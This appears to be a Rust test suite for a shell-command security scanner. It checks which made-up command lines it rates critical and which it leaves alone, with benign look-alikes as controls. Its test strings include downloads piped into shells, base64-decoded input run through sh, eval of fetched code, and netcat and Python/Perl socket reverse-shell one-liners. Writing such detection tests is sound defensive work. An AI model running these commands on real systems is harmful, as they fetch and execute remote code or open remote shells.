//! How a command line is judged, word by word: what a pipe leads into, what decodes, what is only
//! text that looks like it. Made-up command lines; nothing is run.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::Severity;

fn worst(cmd: &str) -> Option<Severity> {
    analyze_command(cmd, &Config::default()).into_iter().map(|i| i.severity).max()
}

fn reasons(cmd: &str) -> Vec<String> {
    analyze_command(cmd, &Config::default()).into_iter().map(|i| i.reason).collect()
}

#[test]
fn a_filter_after_a_download_is_not_code_that_runs() {
    for cmd in [
        "curl -s https://api.example.org/v1 | python3 -m json.tool",
        "curl -s https://api.example.org/v1 | perl -pe 's/a/b/'",
        "wget -qO- https://example.org/x | python3 script.py",
        "curl -s https://example.org/x | sh script.sh",
        "curl -s https://example.org/x | jq .",
    ] {
        assert!(worst(cmd) < Some(Severity::High), "{cmd}: {:?}", reasons(cmd));
        assert!(
            !reasons(cmd).iter().any(|r| r.contains("runs code directly") || r.contains("straight into a shell")),
            "{cmd}"
        );
    }
}

#[test]
fn a_download_piped_into_a_shell_or_an_interpreter_is_critical_in_every_spelling() {
    for cmd in [
        "curl -s https://example.org/x | sh",
        "curl -s https://example.org/x |sh",
        "curl -s https://example.org/x | bash",
        "curl -s https://example.org/x | dash",
        "curl -s https://example.org/x | zsh",
        "curl -s https://example.org/x | sudo sh",
        "curl -s https://example.org/x | sudo -u root bash",
        "curl -s https://example.org/x |sh -s",
        "curl -s https://example.org/x | bash -s -- --install",
        "curl -s https://example.org/x | env FOO=1 sh",
        "curl -s https://example.org/x | /bin/sh",
        "curl -s https://example.org/x | python",
        "curl -s https://example.org/x | python3 -",
        "curl -s https://example.org/x | perl",
        "wget -qO- https://example.org/x | sudo bash -",
    ] {
        assert_eq!(worst(cmd), Some(Severity::Critical), "{cmd}: {:?}", reasons(cmd));
    }
    // without a download it is still a pipe into code
    assert_eq!(worst("cat file | dash"), Some(Severity::High));
    assert_eq!(worst("echo hi | tr a b"), None);
}

#[test]
fn decoding_is_found_whichever_program_does_it() {
    for cmd in [
        "echo aGk= | openssl base64 -d | sh",
        "echo aGk= | openssl enc -d -a | sh",
        "echo aGk= | openssl enc -base64 -d",
        "echo aGk= | base64 -D | sh",
        "echo aGk= | base64 --decode",
        "echo aGk= | base64 -di",
        "echo aGk= | sudo base64 -d",
    ] {
        assert!(reasons(cmd).iter().any(|r| r.contains("decodes base64")), "{cmd}: {:?}", reasons(cmd));
        assert_eq!(worst(cmd), Some(Severity::Critical), "{cmd}");
    }
    for cmd in ["echo 6869 | xxd -r -p | sh", "xxd -r -p dump.hex > prog", "echo 6869 | xxd -revert"] {
        assert!(reasons(cmd).iter().any(|r| r.contains("decodes hex")), "{cmd}: {:?}", reasons(cmd));
    }
    // encoding is not decoding
    assert!(!reasons("cat file | base64").iter().any(|r| r.contains("decodes")));
    assert!(!reasons("openssl base64 -in file").iter().any(|r| r.contains("decodes")));
    assert!(!reasons("xxd file").iter().any(|r| r.contains("decodes")));
}

#[test]
fn eval_is_a_word_or_a_call_not_the_end_of_a_name() {
    assert!(!reasons("echo medieval times").iter().any(|r| r.contains("eval")), "{:?}", reasons("echo medieval times"));
    assert!(!reasons("python3 -c 'import codec; codec(1)'").iter().any(|r| r.contains("eval/exec")));
    assert!(reasons("eval \"$(curl x)\"").iter().any(|r| r.contains("eval/exec")));
    assert!(reasons("sh -c 'eval $x'").iter().any(|r| r.contains("eval/exec")));
    assert!(reasons("python3 -c 'eval(input())'").iter().any(|r| r.contains("eval/exec")));
    assert!(reasons("python3 -c 'x=1; exec(open(f).read())'").iter().any(|r| r.contains("eval/exec")));
}

#[test]
fn a_home_folder_named_as_an_argument_is_not_a_program_from_it() {
    assert_eq!(worst("ls /home/anna"), None);
    assert_eq!(worst("tar czf /backup/x.tgz /home/anna/docs"), None);
    // a program started from a home folder is
    assert_eq!(worst("/home/anna/bin/tool --run"), Some(Severity::High));
    assert_eq!(worst("sh -c '/home/anna/bin/tool'"), Some(Severity::High));
    assert_eq!(worst("python3 /home/anna/tool.py"), Some(Severity::High));
}

#[test]
fn a_quoted_command_is_read_inside_its_quotes() {
    assert_eq!(worst("sh -c 'curl http://198.51.100.7/x | sh'"), Some(Severity::Critical));
    assert_eq!(worst("Exec=sh -c 'curl http://198.51.100.7/x | sh'"), Some(Severity::Critical));
    assert_eq!(worst("bash -c \"echo aGk= | openssl base64 -d | sh\""), Some(Severity::Critical));
}

#[test]
fn downloaded_code_run_through_a_substitution_is_critical() {
    let url = "http://203.0.113.5/x";
    for tool in ["curl -fsSL", "wget -qO-", "/usr/bin/curl -s", "/usr/bin/wget -O -"] {
        for form in [
            "sh -c \"$(GET)\"",
            "/bin/bash -c \"$(GET)\"",
            "sudo bash -lc \"$(GET)\"",
            "bash <(GET)",
            "source <(GET)",
            ". <(GET)",
            "bash < <(GET)",
            "sh <<< \"$(GET)\"",
            "eval \"$(GET)\"",
            "eval `GET`",
            "sh -c \"`GET`\"",
            "bash <( GET )",
            "python3 -c \"$(GET)\"",
            "perl -e \"$(GET)\"",
            "python3 <(GET)",
            "$(GET)",
            "cd /opt && `GET`",
            "echo \"$(GET)\" | sh",
            "sh -c 'eval \"$(GET)\"'",
            "x=$(GET); eval \"$x\"",
            "x=`GET`; sh -c \"${x}\"",
        ] {
            let command = form.replace("GET", &format!("{tool} {url}"));
            assert_eq!(worst(&command), Some(Severity::Critical), "{command}: {:?}", reasons(&command));
        }
    }
}

#[test]
fn downloaded_data_that_is_not_run_is_not_critical() {
    for command in [
        "x=$(curl -s http://203.0.113.5/x)",
        "export x=\"$(wget -qO- http://203.0.113.5/x)\"",
        "version=`curl -s http://203.0.113.5/version`; echo \"$version\"",
        "echo \"$(curl -s http://203.0.113.5/x)\"",
        "bash report.sh \"$(curl -s http://203.0.113.5/x)\"",
        "python3 tool.py <(curl -s http://203.0.113.5/x)",
        "diff <(curl -s http://203.0.113.5/a) b",
        "sh -c 'echo \"$1\"' _ \"$(curl -s http://203.0.113.5/x)\"",
        "if [ -n \"$(curl -s http://203.0.113.5/x)\" ]; then echo up; fi",
        "eval \"$(ssh-agent -s)\"",
        "eval \"$(command -v curl)\"",
    ] {
        assert_ne!(worst(command), Some(Severity::Critical), "{command}: {:?}", reasons(command));
    }
}

#[test]
fn a_script_s_own_arguments_are_not_inline_code() {
    // the flags after the script belong to it: no reverse shell, no inline code at all
    for cmd in [
        "python3 /usr/bin/app -c /etc/app/socket.conf",
        "node /opt/app/server.js -e production --connect db",
        "perl /usr/share/x/connect.pl -e 5",
        "python3 /opt/app/run.py --connect db -vc",
        // a value-taking flag's value is no script and no code
        "python3 -W ignore /opt/app/run.py -c socket",
        "python3 -X dev /opt/app/run.py -c socket",
        "python3 -m http.server -c socket",
        "ruby -r json /opt/app/x.rb -e connect",
        "node -r dotenv/config /opt/app/x.js -e connect",
    ] {
        assert!(
            !reasons(cmd).iter().any(|r| r.contains("inline") || r.contains("reverse shell")),
            "{cmd}: {:?}",
            reasons(cmd)
        );
    }
    // a word that only holds pty is no terminal
    assert!(worst("python3 -c 'print(\"empty\")'") < Some(Severity::Critical));
    for cmd in [
        "python3 -Ic 'import socket'",
        "python3 -c 'import pty; pty.spawn(\"/bin/sh\")'",
        "python3 -W ignore -c 'import socket'",
        "perl -e 'use Socket'",
        "ruby -rsocket -e 'TCPSocket.new(1)'",
    ] {
        assert_eq!(worst(cmd), Some(Severity::Critical), "{cmd}: {:?}", reasons(cmd));
    }
}

#[test]
fn reverse_shells_that_0_40_62_found_and_more_ways_to_give_code_are_critical() {
    for cmd in [
        // 0.40.62 found these; 0.40.63 took perl's -l, -0, -d and -C for options that eat the rest
        // of the word, and a redirection or a value with a blank for the script
        "perl -le 'use Socket;connect(S,1)'",
        "perl -lne 'use Socket;connect(S,1)'",
        "perl -de 'use Socket;connect(S,1)'",
        "python3 2>/dev/null -c 'import socket'",
        "python3 -W \"ignore a\" -c 'import socket'",
        "python3 --check-hash-based-pycs always -c 'import socket'",
        "node --require x -e 'require(\"net\").connect(443,\"1.2.3.4\")'",
        // and these, which no version found
        "perl -0ne 'use Socket;connect(S,1)'",
        "perl -E 'use Socket;connect(S,1)'",
        "node --eval 'require(\"net\").connect(443,\"1.2.3.4\")'",
        "node -p 'require(\"net\").connect(443,\"1.2.3.4\")'",
        "perl -CSD -e 'use Socket;connect(S,1)'",
        "perl -l012 -e 'use Socket;connect(S,1)'",
        // a variable before the option may be empty or hold more options (0.40.64 stopped there)
        "python3 $X -c 'import socket'",
        "python3 ${X} -c 'import socket'",
        "python3 -u $OPTS $MORE -c 'import socket'",
        "perl $1 -e 'use Socket;connect(S,1)'",
    ] {
        assert_eq!(worst(cmd), Some(Severity::Critical), "{cmd}: {:?}", reasons(cmd));
    }
    // a variable in a script's place followed by the script's own flags is still no inline code
    // when a real script stands before it
    assert!(!reasons("python3 /opt/app/run.py $X -c socket").iter().any(|r| r.contains("inline")));
    // the value of an option is no code: perl -i takes the rest of its word as the backup's ending
    for cmd in ["perl -ie /opt/x.pl -e connect", "perl -Mstrict /opt/x.pl -e connect"] {
        assert!(!reasons(cmd).iter().any(|r| r.contains("reverse shell")), "{cmd}: {:?}", reasons(cmd));
    }
}

#[test]
fn a_command_in_parentheses_or_a_substitution_is_judged_as_written_out() {
    // each gives nothing in 0.40.64, the same command without the parentheses a finding
    for (cmd, bare) in [
        ("(nc -e /bin/sh 1.2.3.4 443) &", "nc -e /bin/sh 1.2.3.4 443"),
        ("(python3 -c 'import socket')", "python3 -c 'import socket'"),
        ("$(python3 -c 'import socket')", "python3 -c 'import socket'"),
        ("x=$(python3 -c 'import socket')", "python3 -c 'import socket'"),
        ("`usermod -aG sudo anna`", "usermod -aG sudo anna"),
        ("(usermod -aG sudo anna)", "usermod -aG sudo anna"),
        ("true;(python3 -c 'import socket')&", "python3 -c 'import socket'"),
        ("echo \"$(python3 -c 'import socket')\"", "python3 -c 'import socket'"),
        ("echo \"`usermod -aG sudo anna`\"", "usermod -aG sudo anna"),
        ("!python3 -c 'import socket'", "python3 -c 'import socket'"),
        ("py\\thon3 -c 'import socket'", "python3 -c 'import socket'"),
        ("( curl -s http://x/a | sh )", "curl -s http://x/a | sh"),
    ] {
        assert!(worst(bare).is_some(), "{bare}");
        assert_eq!(worst(cmd), worst(bare), "{cmd}: {:?}", reasons(cmd));
    }
    // a parenthesis inside quoted code does not cut the code, and one in double quotes is text
    assert_eq!(worst("perl -e 'use Socket;connect(S,1)'"), Some(Severity::Critical));
    assert_eq!(worst("perl -e \"use Socket;connect(S,1)\""), Some(Severity::Critical));
    assert_eq!(worst("echo '(usermod -aG sudo anna)'"), worst("echo 'usermod -aG sudo anna'"));
}
